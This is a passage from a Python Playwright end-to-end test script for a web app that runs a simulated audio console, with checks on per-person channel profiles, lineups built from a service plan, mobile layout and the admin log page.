                    parent.postMessage({ type: 'docs', ref }, '*');
                })""")
            await tf.locator("#tree .node.person button", has_text="Alex").click()
            await tf.locator("#personProfile").click(); await tf.locator("#makeName").fill("Everything")
            for n in range(17, 33): await tf.locator(f"#makeInputs button[data-n='{n}']").click()
            for n in range(9, 17): await tf.locator(f"#makeEars button[data-n='{n}']").click()
            await tf.locator("#makeRead", has_text="Read 16 inputs and 8 buses").wait_for()
            await tf.locator("#makeGroups label", has_text="Sends into the ears").wait_for()
            await tf.locator("#makeNone").click()
            none = await tf.locator("#makeGroups input:checked").count()
            await tf.locator("#makeAll").click()
            check("every group is unchecked or checked at once", none == 0 and await tf.locator("#makeGroups input:checked").count() == await tf.locator("#makeGroups input").count())
            await tf.locator("#makeRead").click(); await tf.locator("#oneName", has_text="Everything").wait_for()
            read = await tf.locator("#oneRead").inner_text()
            check("sixteen inputs and eight buses are read into one profile", "2368 settings" in read, read)
            await tf.evaluate("(values) => parent.postMessage({ type: 'set-many', plugin: 'sim-console', values, ref: 90007 }, '*')", {"console/input/17/own/eq/low-gain": "2"})
            await board_has({"console/input/17/own/eq/low-gain": "2"})
            await tf.locator("#again").click(); await tf.locator("#againSummary", has_text="1 setting differs").wait_for()
            await tf.locator("#againLabel").fill("Second"); await tf.locator("#againSave").click()
            await tf.locator("#oneRead", has_text="Second").wait_for()
            await tf.locator("#older .row").wait_for()
            # What the hub sends this page about its documents is written down, to see what it asks for and when.
            await tf.evaluate("""() => {
                window.__sent = [];
                addEventListener('message', (e) => {
                    if (e.data?.type === 'docs') window.__sent.push({ names: !!e.data.names, ids: e.data.ids || null, got: (e.data.docs || []).map((d) => d.id) });
                });
            }""")
            async def again():
                # The page asks for what is kept from the top, as it does when its link to the hub comes back:
                # the names, then every document that is not a page. Done when all of those have been answered.
                start = await tf.evaluate("() => window.__sent.length")
                await tf.evaluate("() => parent.postMessage({ type: 'docs', names: true, ref: 98000 + Math.floor(Math.random() * 900) }, '*')")
                await tf.wait_for_function("""(start) => {
                    const since = window.__sent.slice(start), names = since.find((m) => m.names);
                    if (!names) return false;
                    const had = new Set(since.filter((m) => m.ids).flatMap((m) => m.ids));
                    return names.got.filter((id) => !id.startsWith('page-')).every((id) => had.has(id));
                }""", arg=start)
                return start
            sent_since = lambda start: tf.evaluate("(start) => window.__sent.slice(start)", start)
            pages_in = lambda sent: sorted(i for m in sent if m["ids"] is not None for i in m["got"] if i.startswith("page-"))
            # The page shows the new version at once and the hub is told behind it. Asking the hub for everything
            # again makes the page read it all again, which may be before the hub has the new version.
            await again()
            await tf.locator("#oneRead", has_text="2368 settings").wait_for()
            read = await tf.locator("#oneRead").inner_text()
            check("reading everything again while a save is on its way does not put the page back to what the hub had", "Second" in read and await tf.locator("#older .row").count() == 1, read)
            held = await kept()
            for _ in range(100):
                if any(d[0] == "profile-everything" and d[4] == 2 for d in held): break
                await owner.wait_for_timeout(100); held = await kept()
            mine = [d for d in held if d[0] == "profile-everything" or d[2] == "profile-everything"]
            pages = [d for d in mine if d[1] == "values"]
            check("two versions of it are more than one document holds, so the hub keeps it in pages, each within what a document can be", len(pages) >= 1 and sum(d[3] for d in mine) > 64 * 1024 and all(d[3] < 64 * 1024 for d in held) and any(d[0] == "profile-everything" and d[4] == 2 for d in mine), str(mine))
            # Read again now that the hub has all of it: this time the page shows the hub's own copy. It is not
            # sent everything. It takes the names, then every document but the pages, then the pages of the one
            # profile that is open.
            start = await again()
            await tf.locator("#oneRead", has_text="2368 settings").wait_for()
            read = await tf.locator("#oneRead").inner_text()
            check("read back from the hub, the profile is whole", "Second" in read and "could not be found" not in read and await tf.locator("#older .row").count() == 1 and await tf.locator("#loading").is_hidden(), read)
            sent = await sent_since(start)
            listed = [m for m in sent if m["names"]]; named = [m for m in sent if m["ids"] is not None]
            rest = sorted(i for i in listed[0]["got"] if not i.startswith("page-"))
            its = sorted(d[0] for d in held if d[1] == "values" and d[2] == "profile-everything")
            check("opening, the page is sent the names and then every document but the pages, a few at a time", len(listed) == 1 and "team" in rest and "profile-everything" in rest and sorted(i for m in named for i in m["ids"] if not i.startswith("page-")) == rest and all(len(m["ids"]) <= 25 for m in named), str([[m["names"], len(m["ids"] or [])] for m in sent]))
            check("then the pages of the profile that is open, and nothing else", len(its) >= 1 and pages_in(sent) == its, f"{its} | {[m['got'] for m in named]}")
            # With another profile open, its pages stay at the hub until something wants them.
            await tf.locator("#tree .node.profile button", has_text="White Schecter").click()
            await tf.locator("#oneName", has_text="White Schecter").wait_for()
            start = await again()
            await tf.locator("#oneName", has_text="White Schecter").wait_for()
            await owner.wait_for_timeout(300)
            check("with another profile open, none of the big one's pages are sent", pages_in(await sent_since(start)) == [], str(await sent_since(start)))
            # Put on the lineup and previewed with everyone, they are sent then, and the preview is of all of it.
            await tf.locator("#tree .node.profile", has_text="Everything").locator("input").check()
            await tf.locator("#queue .item", has_text="Everything").wait_for()
            # The board is made to differ in one setting that is kept in a page, so a preview of part of it would miss it.
            await tf.evaluate("(values) => parent.postMessage({ type: 'set-many', plugin: 'sim-console', values, ref: 90031 }, '*')", {"console/input/17/own/eq/low-gain": "0"})
            await board_has({"console/input/17/own/eq/low-gain": "0"})
            await tf.locator("#previewAll").click(); await tf.locator("#allSummary").wait_for()
            said = await tf.locator("#queue .item", has_text="Everything").locator(".result").inner_text()
            check("previewed with the lineup, its pages are sent then and all of it is compared with the board", pages_in(await sent_since(start)) == its and "would change" in said and "failed" not in said, said)
            await tf.evaluate("(values) => parent.postMessage({ type: 'set-many', plugin: 'sim-console', values, ref: 90032 }, '*')", {"console/input/17/own/eq/low-gain": "2"})
            await board_has({"console/input/17/own/eq/low-gain": "2"})
            await tf.locator("#tree .node.profile", has_text="Everything").locator("input").uncheck()
            await tf.locator("#queue .item", has_text="Everything").wait_for(state="detached")
            await tf.locator("#tree .node.profile button", has_text="Everything").click()
            await tf.locator("#oneRead", has_text="2368 settings").wait_for()
            await tf.locator("#older .row button", has_text="Use this one").click()
            await tf.locator("#oneRead:not(:has-text('Second'))").wait_for()
            await tf.locator("#preview").click(); await tf.locator("#previewSummary").wait_for()
            said = await tf.locator("#previewSummary").inner_text()
            check("the older version, whichever of them is in pages, previews as one setting to change among all of them", said.startswith("1 setting would change on input 17") and said.endswith("2271 already match."), said)
            await tf.locator("#apply").click(); await tf.locator("#applied").wait_for()
            check("and Apply puts it back", await board_has({"console/input/17/own/eq/low-gain": "0"}), await tf.locator("#applied").inner_text())
            await tf.locator("#remove").click(); await tf.locator("#remove", has_text="Confirm remove").click()
            await tf.locator("#tree .node.profile", has_text="Everything").wait_for(state="detached")
            await owner.wait_for_timeout(300)
            left = [d for d in await kept() if d[2] in ("profile-everything", "undo-profile-everything") or d[0] in ("profile-everything", "undo-profile-everything")]
            check("removed, its pages and its way back go with it", left == [], str(left))
            # What is somebody's is more than channels: the bus they hear has a level and a sound of its own, and
            # an effect can be theirs. A singer's channel, their ears and their reverb are one profile.
            chain = {"console/bus/7/fader": -4, "console/bus/7/own/eq/low-gain": "2", "console/section/fx/2/model/name": "DELAY", "console/section/fx/2/par/time": "2.5"}
            await tf.evaluate("(values) => parent.postMessage({ type: 'set-many', plugin: 'sim-console', values, ref: 90008 }, '*')", chain)
            await board_has(chain)
            await tf.locator("#tree .node.person button", has_text="Sam").click()
            await tf.locator("#personProfile").click(); await tf.locator("#makeName").fill("Vocal chain")
            offered = await tf.locator("#makeSections button").all_inner_texts()
            check("the board's other sections are offered by the names the board gives them", [" ".join(t.split()) for t in offered] == ["dca 1", "dca 2", "fx 1", "fx 2", "fx 3", "fx 4"], str(offered))
            await tf.locator("#makeInputs button[data-n='20']").click()
            await tf.locator("#makeEars button[data-n='7']").click()
            await tf.locator("#makeSections button[data-n='fx/2']").click()
            await tf.locator("#makeRead", has_text="Read input 20 and bus 7 and fx 2").wait_for()
            await tf.locator("#makeGroups label", has_text="Other sections (3)").wait_for()
            check("an effect is taken whole unless unchecked, and a bus's own mute and fader only when asked for", await tf.locator("#makeGroups label", has_text="Other sections").locator("input").is_checked() and not await tf.locator("#makeGroups label", has_text="Bus mute and fader").locator("input").is_checked())
            await tf.locator("#makeGroups label", has_text="Bus mute and fader").locator("input").check()
            await tf.locator("#makeRead").click(); await tf.locator("#oneName", has_text="Vocal chain").wait_for()
            read = await tf.locator("#oneRead").inner_text()
            heads = [" ".join(h.split()) for h in await tf.locator("#groups h3.place").all_inner_texts()]
            check("the profile holds the input, the bus itself and the effect", "from input 20 and bus 7 and fx 2" in read and heads == ["Input 20 Input 20", "Bus 7 Bus 7", "fx 2"], f"{read} {heads}")
            labels = [t.split("\n")[0].strip() for t in await tf.locator("#places label").all_inner_texts()]
            check("and each can be put somewhere else of its own kind: an effect on any other effect", labels == ["Input", "Ears", "fx"] and await tf.locator("#places select[data-sec='1'] option").evaluate_all("els => els.map(e => e.value)") == ["fx/1", "fx/2", "fx/3", "fx/4"], str(labels))
            await tf.locator("#places select[data-in='1']").select_option("21")
            await tf.locator("#places select[data-ear='1']").select_option("8")
            await tf.locator("#places select[data-sec='1']").select_option("fx/4")
            await tf.locator("#preview").click(); await tf.locator("#previewSummary").wait_for()
            said = await tf.locator("#previewSummary").inner_text(); changes = " ".join((await tf.locator("#previewChanges").inner_text()).split())
            check("its preview is of the other input, the other bus and the other effect", said.startswith("4 settings would change on input 21 (Input 21), bus 8 and fx 4."), said)
            check("with the bus's own settings under the bus, and the effect's under the effect", "Bus 8 Bus 8 Mute and fader fader 0 → -4 eq low-gain 0 → 2" in changes and "fx 4 model name REVERB → DELAY par time 1.5 → 2.5" in changes, changes)
            if shots: await owner.screenshot(path=f"{shots}/37-team-bus-and-effect.png", full_page=True)
            await tf.locator("#apply").click(); await tf.locator("#applied").wait_for()
            there = {"console/bus/8/fader": -4, "console/bus/8/own/eq/low-gain": "2", "console/section/fx/4/model/name": "DELAY", "console/section/fx/4/par/time": "2.5"}
            check("Apply sets the bus and the effect it was pointed at", await board_has(there), await tf.locator("#applied").inner_text())
            await tf.locator("#undo").click(); await tf.locator("#undone").wait_for()
            check("and Undo puts them back", await board_has({"console/bus/8/fader": 0, "console/bus/8/own/eq/low-gain": "0", "console/section/fx/4/model/name": "REVERB", "console/section/fx/4/par/time": "1.5"}))
            await tf.locator("#tree .node.profile", has_text="Vocal chain").locator("input").check()
            await tf.locator("#queue .item", has_text="Vocal chain").wait_for()
            check("on the lineup it is headed for an input, a bus and an effect", await tf.locator("#queue .item", has_text="Vocal chain").locator("select").evaluate_all("els => els.map(e => e.value)") == ["20", "7", "fx/2"])
            await tf.locator("#remove").click(); await tf.locator("#remove", has_text="Confirm remove").click()
            await tf.locator("#tree .node.profile", has_text="Vocal chain").wait_for(state="detached")
            await tf.locator("#queue .item", has_text="Vocal chain").wait_for(state="detached")
            # A plan says who is down for what. Given one, the screen offers the lineup that would make.
            check("with no plan given to the screen, the lineup says nothing of one", await tf.locator("#planRow").is_hidden())
            await admin("/admin/api/screen/connections", {"id": "team", "drivers": ["sim-console", "sim-plan"], "confirm": OWNER_PIN})
            await owner.goto(base + "/s/team"); await owner.wait_for_timeout(1200)
            tf = next((f for f in owner.frames if "/screens/team/" in f.url), None)
            await tf.locator("#planRow").wait_for()
            check("given a plan, the lineup says what the next occasion is and how many positions are filled", (await tf.locator("#planSaid").inner_text()).startswith("Sunday morning, ") and (await tf.locator("#planSaid").inner_text()).endswith(": 5 positions filled."), await tf.locator("#planSaid").inner_text())
            before = await tf.locator("#queue .item b").all_inner_texts()
            await tf.locator("#fromPlan").click(); await tf.locator("#planSummary").wait_for()
            rows = [" ".join(t.split()) for t in await tf.locator("#planRows > div").all_inner_texts()]
            check("nobody on the plan is anybody here yet, and it says what to do about each", await tf.locator("#planSummary").inner_text() == "The plan has 6 positions. 0 have a profile to put on." and rows[0].startswith("Ada Okafor, Vocals Not put on: nobody here is Ada Okafor.") and rows[5] == "Eli Stone, Slides Not put on: declined", str(rows))
            check("looking is not changing: the lineup is as it was", await tf.locator("#queue .item b").all_inner_texts() == before and "taken off: " in await tf.locator("#planOff").inner_text())
            # Sam is who the plan calls Ada Okafor, and Electric is what the plan calls Acoustic guitar. Vocals
            # is called the same in both, so nothing has to be said about it.
            await tf.locator("#byPerson").click()
            await tf.locator("#tree .node.person button", has_text="Sam").click()
            names = await tf.locator("#personPlan option").all_inner_texts()
            check("a person is linked to someone on the plan, chosen by name", names == ["Whoever has this name", "Ada Okafor", "Ben Ruiz", "Chloe Tan", "Dev Patel", "Eli Stone"], str(names))
            await tf.locator("#personPlan").select_option(label="Ada Okafor"); await tf.locator("#personPlan").evaluate("e => e.blur()")
            await tf.locator("#byPart").click()
            await tf.locator("#tree .node.part button", has_text="Electric").click()
            await tf.locator("#partPosition").select_option("Acoustic guitar"); await tf.locator("#partPosition").evaluate("e => e.blur()")
            await tf.locator("#partPositions .chip", has_text="Acoustic guitar").wait_for()
            check("a part is said to stand for a position on the plan, and that position is no longer offered", "Acoustic guitar" not in await tf.locator("#partPosition option").all_inner_texts())
            await tf.locator("#fromPlan").click(); await tf.locator("#planSummary").wait_for()
            rows = [" ".join(t.split()) for t in await tf.locator("#planRows > div").all_inner_texts()]
            check("two positions on the plan are two profiles: the usual one for each part", await tf.locator("#planSummary").inner_text() == "The plan has 6 positions. 2 have a profile to put on." and rows[:2] == ["Ada Okafor, Vocals Lead vocal (Sam, Vocals)", "Ada Okafor, Acoustic guitar White Schecter (Sam, Electric)"], str(rows))
            check("and what the plan does not have would come off", await tf.locator("#planOff").inner_text() == "Not on the plan, so taken off: Keys.")
            if shots: await owner.screenshot(path=f"{shots}/38-team-from-plan.png", full_page=True)
            await tf.locator("#usePlan").click()
            await tf.locator("#queue .item", has_text="Keys").wait_for(state="detached")
            now = await tf.locator("#queue .item").evaluate_all("els => els.map(e => [e.querySelector('b').textContent, e.querySelector('select').value])")
            check("Use this lineup makes it the lineup, and what was already on stays headed where it was", now == [["White Schecter", "7"], ["Lead vocal", "8"]], str(now))
            # The other guitar is swapped in by hand. Filling from the plan again keeps it.
            await tf.locator("#tree .node.profile", has_text="Black G&L").locator("input").check()
            await tf.locator("#queue .item", has_text="Black G&L").wait_for()
            await tf.locator("#fromPlan").click(); await tf.locator("#planSame").wait_for()
            rows = [" ".join(t.split()) for t in await tf.locator("#planRows > div").all_inner_texts()]
            check("a profile swapped in by hand for the same part is the one the plan keeps", rows[1] == "Ada Okafor, Acoustic guitar Black G&L (Sam, Electric)" and await tf.locator("#usePlan").count() == 0, str(rows))
            await tf.locator("#byPart").click()
            # A part with profiles tagged with it, or a person who has some, is not removed from under them.
            await tf.locator("#tree .node.part button", has_text="Electric").click()
            await tf.locator("#partRemove").click()
            check("a part that profiles are tagged with is not removed", "Not removed" in await tf.locator("#partSaid").inner_text() and await tf.locator("#tree .node.part button", has_text="Electric").count() == 1)
            # On a phone the same three things are one under another.
            await owner.set_viewport_size(phone_size); await owner.wait_for_timeout(300)
            cols = [await tf.locator(s).bounding_box() for s in ("#treeCard", "#middle", "#lineupCard")]
            check("on a phone the team, what is selected and the lineup are one under another", cols[0]["y"] + cols[0]["height"] <= cols[1]["y"] and cols[1]["y"] + cols[1]["height"] <= cols[2]["y"] and cols[0]["x"] == cols[1]["x"], str(cols))
            if shots: await owner.screenshot(path=f"{shots}/32-team-phone.png", full_page=True)
            await tf.locator("#partProfile").click(); await tf.locator("#makeInputs button[data-n='48']").wait_for()
            wide = await tf.evaluate("() => [document.documentElement.clientWidth, Math.max(...[...document.querySelectorAll('#makeInputs button, #makeEars button')].map(b => b.getBoundingClientRect().right)), Math.min(...[...document.querySelectorAll('#makeInputs button')].map(b => b.getBoundingClientRect().height))]")
            check("and the inputs and buses to pick from wrap inside it, each big enough for a thumb", wide[1] <= wide[0] and wide[2] >= 44, str(wide))
            if shots: await owner.screenshot(path=f"{shots}/35-team-new-profile-phone.png", full_page=True)
            await tf.locator("#makeBack").click()
        await owner.set_viewport_size(phone_size)

        # The log, where a superuser reads what happened. By now a great deal has.
        await owner.set_viewport_size({"width": 1280, "height": 900})
        await owner.goto(base + "/admin"); await owner.locator("#homeLogLines a").first.wait_for()
        check("Home shows the last few things that happened, and the way to the rest", await owner.locator("#homeLogLines a").count() == 6 and await owner.locator("#homeLog a", has_text="View log").is_visible())
        # The page says which address its lines answer, so a check never reads the lines of the one before.
        async def log_shows(search):
            await owner.wait_for_function("(s) => location.search === s && document.getElementById('secLog').dataset.shows === s", arg=search)
        await owner.locator("#homeLog a", has_text="View log").click(); await log_shows("")
        check("the log is part of Home, at an address of its own", owner.url.endswith("/admin/log") and await places_shown() == ["log"] and await owner.title() == "Log | Skillfully" and await owner.locator("#places a[aria-current]").inner_text() == "Home", owner.url)
        said = await owner.locator(".logline b").all_inner_texts()
        check("each entry is a line of words, newest first, and a request is one line: what became of it", len(said) == 50 and "Requested" not in said and "Changed" in said and await owner.locator(".logday").first.inner_text() == "Today" and await owner.locator("#logOlder").is_visible(), str(said[:6]))
        # Found by its place in the log: newer entries can arrive above it while this goes on.
        seq = await owner.locator(".logline", has=owner.locator("b", has_text=re.compile(r"^Changed$"))).first.get_attribute("data-seq")
        changed = owner.locator(f".logline[data-seq='{seq}']")
        await changed.locator("summary").click()
        inside = await changed.locator(".logbody pre").inner_text()
        check("a line opens to the entry itself, as it was written", json.loads(inside).get("key") and "command.confirmed" in await changed.locator(".logbody dl").inner_text(), inside[:120])
        await owner.locator("#logOlder").click()
        for _ in range(40):
            if await owner.locator(".logline").count() > 50: break
            await owner.wait_for_timeout(100)
        check("older entries are added below, and an open line stays open", await owner.locator(".logline").count() > 50 and await changed.get_attribute("open") is not None, str(await owner.locator(".logline").count()))
        await changed.locator("a", has_text="Show this request").click(); await owner.wait_for_function("() => location.search.includes('trace=') && document.getElementById('secLog').dataset.shows === location.search")
        one = await owner.locator(".logline b").all_inner_texts()
        check("one request can be shown alone, with the asking and what became of it", "Requested" in one and "Changed" in one and len(one) <= 6 and "One request" in await owner.locator("#logOnly").inner_text(), str(one))
        await owner.locator("#logOnly button").click(); await log_shows("")
        await owner.get_by_role("button", name="Problems").click(); await log_shows("?kind=problems")
        lines, bad = await owner.locator(".logline").count(), await owner.locator(".logline.bad").count()
        check("it narrows to what went wrong, and the address says so", lines == bad and (lines > 0 or await owner.locator("#logNone").is_visible()) and await owner.get_by_role("button", name="Problems").get_attribute("aria-pressed") == "true", f"{lines} {bad}")
        await owner.go_back(); await log_shows("")
        await owner.locator("#logDevice").select_option("sim-switch"); await log_shows("?device=sim-switch")
        about = await owner.locator(".logline summary").all_inner_texts()
        check("and to one device", len(about) > 0 and all("Simulated switch" in a for a in about), str(about[:3]))
        if shots: await owner.screenshot(path=f"{shots}/40-log.png", full_page=True)
        await owner.set_viewport_size(phone_size); await owner.goto(base + "/admin/log"); await log_shows("")
        fits = await owner.evaluate("() => [document.documentElement.scrollWidth, document.documentElement.clientWidth]")
        check("on a phone a line is a few short rows and nothing runs off the side", fits[0] <= fits[1], str(fits))
        if shots: await owner.screenshot(path=f"{shots}/41-log-phone.png", full_page=True)

        check("no page errors", not unexpected, "; ".join(unexpected))
        await b.close()

asyncio.run(main())
print(f"\n{sum(results)} of {len(results)} checks passed")
sys.exit(0 if all(results) else 1)
